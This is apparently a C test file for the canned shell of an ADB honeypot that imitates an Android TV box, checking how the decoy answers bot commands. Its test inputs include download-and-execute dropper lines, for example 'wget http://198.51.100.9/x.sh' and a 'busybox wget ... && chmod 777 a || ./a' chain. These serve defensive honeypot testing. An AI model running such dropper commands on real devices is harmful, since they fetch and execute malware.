/* Host tests for the adb engine's canned shell (engine_adb/adb.c).
 * Usage: test_adb <blob compiled by tools/packc.py for android-tvbox> */
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include "adb.h"
#include "pack.h"

static int fails, checks;
#define CHECK(c) do { checks++; if (!(c)) { fails++; printf("  FAIL %s:%d: %s\n", __FILE__, __LINE__, #c); } } while (0)

/* adb.c's session code links against decoy_core; this test only drives the
 * canned-shell function, so the I/O API is stubbed out. */
size_t decoy_recv(decoy_session_t *s, uint8_t *buf, size_t cap) { (void)s; (void)buf; (void)cap; return 0; }
bool decoy_send(decoy_session_t *s, const void *buf, size_t len) { (void)s; (void)buf; (void)len; return false; }
void decoy_report_client(decoy_session_t *s, const char *hello, size_t len) { (void)s; (void)hello; (void)len; }

static pack_t p;
static const pack_trap_t *t;

static const char *run(const char *cmd, int *code)
{
    static char out[ADB_SHELL_OUT_MAX + 1];
    adb_shell_respond(t, cmd, strlen(cmd), out, sizeof(out), code);
    return out;
}

int main(int argc, char **argv)
{
    static uint8_t blob[70000];
    FILE *f = argc > 1 ? fopen(argv[1], "rb") : NULL;
    if (f == NULL) { printf("usage: test_adb <packs.bin>\n"); return 2; }
    const size_t len = fread(blob, 1, sizeof(blob), f);
    fclose(f);
    CHECK(pack_parse(blob, len, &p) == PACK_OK);
    t = pack_find_trap(&p, "adb-p281");
    CHECK(t != NULL && t->adb_n_responses > 20);
    if (t == NULL) return 1;

    int code = -1;
    CHECK(strcmp(run("getprop ro.product.cpu.abi", &code), "armeabi-v7a\n") == 0 && code == 0);
    CHECK(strcmp(run("  uname -m  ", &code), "armv7l\n") == 0 && code == 0);            /* trimmed */
    CHECK(strncmp(run("uname -a", &code), "Linux localhost 3.14.29", 23) == 0);         /* longest match */
    CHECK(strcmp(run("uname", &code), "Linux\n") == 0);
    CHECK(strcmp(run("cd /data/local/tmp", &code), "") == 0 && code == 0);              /* prefix + space */
    CHECK(strcmp(run("cdx", &code), "/system/bin/sh: cdx: not found\n") == 0 && code == 127);  /* not a prefix */
    CHECK(strcmp(run("wget http://198.51.100.9/x.sh", &code), "/system/bin/sh: wget: not found\n") == 0 && code == 127);
    CHECK(strcmp(run("sh x.sh", &code), "/system/bin/sh: x.sh: No such file or directory\n") == 0 && code == 127);

    /* A dropper chain: every part answered, exit code of the last. */
    const char *chain = run("cd /data/local/tmp; busybox wget http://x/a && chmod 777 a || ./a\nid", &code);
    CHECK(strstr(chain, "/system/bin/sh: busybox: not found\n") != NULL);
    CHECK(strstr(chain, "/system/bin/sh: ./a: not found\n") != NULL);
    CHECK(strstr(chain, "uid=2000(shell)") != NULL && code == 0);

    /* echo: bots use it to confirm execution. Quotes dropped, -n honoured, printable only. */
    CHECK(strcmp(run("echo hello", &code), "hello\n") == 0 && code == 0);
    CHECK(strcmp(run("echo -n \"x'y\"", &code), "xy") == 0);
    CHECK(strcmp(run("echo", &code), "\n") == 0);
    CHECK(strcmp(run("echo \x1b[31mX", &code), "[31mX\n") == 0);                         /* ESC dropped */
    CHECK(strcmp(run("echoX", &code), "/system/bin/sh: echoX: not found\n") == 0);

    /* {cmd} is cleaned (printable, no quotes) and bounded. */
    CHECK(strcmp(run("\"evil\x01\"", &code), "/system/bin/sh: evil: not found\n") == 0);
    char longcmd[300];
    memset(longcmd, 'A', sizeof(longcmd) - 1);
    longcmd[sizeof(longcmd) - 1] = '\0';
    CHECK(strlen(run(longcmd, &code)) == strlen("/system/bin/sh: : not found\n") + 32);

    /* Output never exceeds the buffer, however long the chain. */
    static char big[8000];
    big[0] = '\0';
    for (int i = 0; i < 400; i++) strcat(big, "id;");
    static char out[ADB_SHELL_OUT_MAX + 1];
    const size_t n = adb_shell_respond(t, big, strlen(big), out, sizeof(out), &code);
    CHECK(n <= ADB_SHELL_OUT_MAX && strlen(out) == n);
    CHECK(adb_shell_respond(t, "id", 2, out, 1, &code) == 0 && out[0] == '\0');          /* cap 1 */
    CHECK(adb_shell_respond(NULL, "id", 2, out, sizeof(out), &code) == 0);

    /* Random lines: no crash, always NUL-terminated within the buffer. */
    unsigned seed = 3;
    static char line[600];
    for (int i = 0; i < 30000; i++) {
        size_t ln = 0;
        seed = seed * 1103515245u + 12345u;
        const size_t want = (seed >> 8) % sizeof(line);
        while (ln < want) {
            seed = seed * 1103515245u + 12345u;
            const char *alph = "id;&|\n echo\"'uname -a getprop ro.product.cpu.abi\x01\xff{cmd}{arg1}";
            line[ln++] = alph[(seed >> 16) % strlen(alph)];
        }
        const size_t m = adb_shell_respond(t, line, ln, out, sizeof(out), &code);
        CHECK(m < sizeof(out) && out[m] == '\0' && (code == 0 || code == 127));
    }
    printf("test_adb: %d/%d checks passed\n", checks - fails, checks);
    return fails != 0;
}
